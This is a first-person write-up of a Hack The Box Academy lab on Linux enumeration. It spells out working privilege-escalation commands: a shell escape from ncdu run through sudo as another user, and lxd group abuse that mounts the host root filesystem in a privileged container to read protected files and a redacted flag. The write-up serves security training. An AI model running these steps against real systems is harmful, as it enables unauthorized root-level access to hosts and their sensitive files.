# Linux Enumeration – Sensitive Information Disclosure

## 1. Objective

Enumerate a Linux environment to identify interesting files that may contain sensitive information and retrieve the challenge flag.

**Platform:** Hack The Box Academy  
**Target:** ACADEMY-LLPE-SUDO  
**Operating System:** Ubuntu 20.04.3 LTS  
**Initial User:** `htb-student`

## 2. Initial Enumeration

After connecting to the target, I began by inspecting the current user and available directories.

```bash
whoami
pwd
ls -la
```

I inspected the system's user accounts:

```bash
cat /etc/passwd
```

This revealed another local account:

```text
lab_adm
```

I then checked the permissions and contents of its home directory.

## 3. Sudo Enumeration

I checked the commands available to the initial user through sudo:

```bash
sudo -l
```

The output showed that `htb-student` could execute `/bin/ncdu` as other users, except root.

```text
(ALL, !root) /bin/ncdu
```

The `ncdu` application supports spawning a shell through its built-in functionality.

I executed it as `lab_adm`:

```bash
sudo -u lab_adm /bin/ncdu /home/lab_adm
```

Inside ncdu, I used the shell escape option (`b`) to spawn a shell.

I verified the current identity:

```bash
whoami
```

The result confirmed access as:

```text
lab_adm
```

This demonstrated how an allowed application can provide access to a shell under the identity used to execute it.

## 4. LXD Enumeration and Privilege Escalation

I inspected the user's group memberships:

```bash
id
```

The output showed membership in the `lxd` group.

I checked the LXD socket permissions:

```bash
ls -la /var/snap/lxd/common/lxd/unix.socket
```

The socket was accessible to members of the `lxd` group.

Since LXD provides container management capabilities through a privileged service, access to its socket represented a potential privilege escalation vector.

I initialized LXD storage and imported a local Alpine Linux image.

I created a container:

```bash
lxc init alpine-local contenedor-pwn
```

I configured a disk device to mount the host filesystem inside the container:

```bash
lxc config device add contenedor-pwn host-root disk source=/ path=/mnt/root recursive=true
```

I enabled privileged container mode:

```bash
lxc config set contenedor-pwn security.privileged true
```

After restarting the container:

```bash
lxc restart contenedor-pwn
```

I entered it:

```bash
lxc exec contenedor-pwn -- sh
```

The host filesystem was now accessible under:

```text
/mnt/root
```

This allowed me to inspect files belonging to the Ubuntu host.

**Technical note:** The shell was running as root inside the privileged container. This provided privileged access to the mounted host filesystem, but did not mean that I had obtained an interactive root shell directly on the host.

## 5. Sensitive File Discovery

I searched the mounted filesystem for files with names containing `flag`:

```bash
find /mnt/root -type f -name '*flag*' 2>/dev/null
```

I also inspected the home directory of `lab_adm`:

```bash
ls -la /mnt/root/home/lab_adm
```

An interesting file was identified:

```text
/mnt/root/home/lab_adm/.viminfo
```

I inspected it:

```bash
cat /mnt/root/home/lab_adm/.viminfo
```

The Vim history contained references to previously opened files, including:

```text
/usr/lib/int-check.sh
/tmp/netplan.sh
```

This was useful because editor history can reveal filenames and paths that are not immediately obvious during directory enumeration.

The `/tmp/netplan.sh` file was not present at the referenced location.

I then inspected the other referenced file:

```bash
cat /mnt/root/usr/lib/int-check.sh
```

The file contained the challenge flag.

**Flag:** `[REDACTED]`

## 6. Key Findings

- The initial user's sudo permissions allowed execution of `ncdu` as another user.
- The application's shell escape functionality provided a shell as `lab_adm`.
- Membership in the `lxd` group provided access to the LXD management socket.
- A privileged container with the host filesystem mounted exposed protected host files.
- The `.viminfo` file revealed previously accessed file paths.
- The internal script `/usr/lib/int-check.sh` contained sensitive information.

## 7. Lessons Learned

1. Always inspect sudo permissions with `sudo -l`.
2. Review allowed applications for shell escape functionality.
3. Check user group memberships, especially groups that provide administrative access to system services.
4. Investigate hidden files and editor histories such as `.viminfo`.
5. Do not overlook internal scripts under directories such as `/usr/lib`.
6. File histories can reveal useful paths even when the original files are no longer present.
7. Access to a privileged container management service can expose the host filesystem.

## 8. Conclusion

This exercise demonstrated the importance of systematic Linux enumeration.

The final discovery was not made through a filename search alone. Inspecting the user's Vim history revealed a previously accessed internal script, which ultimately contained the challenge flag.

The challenge was successfully completed.
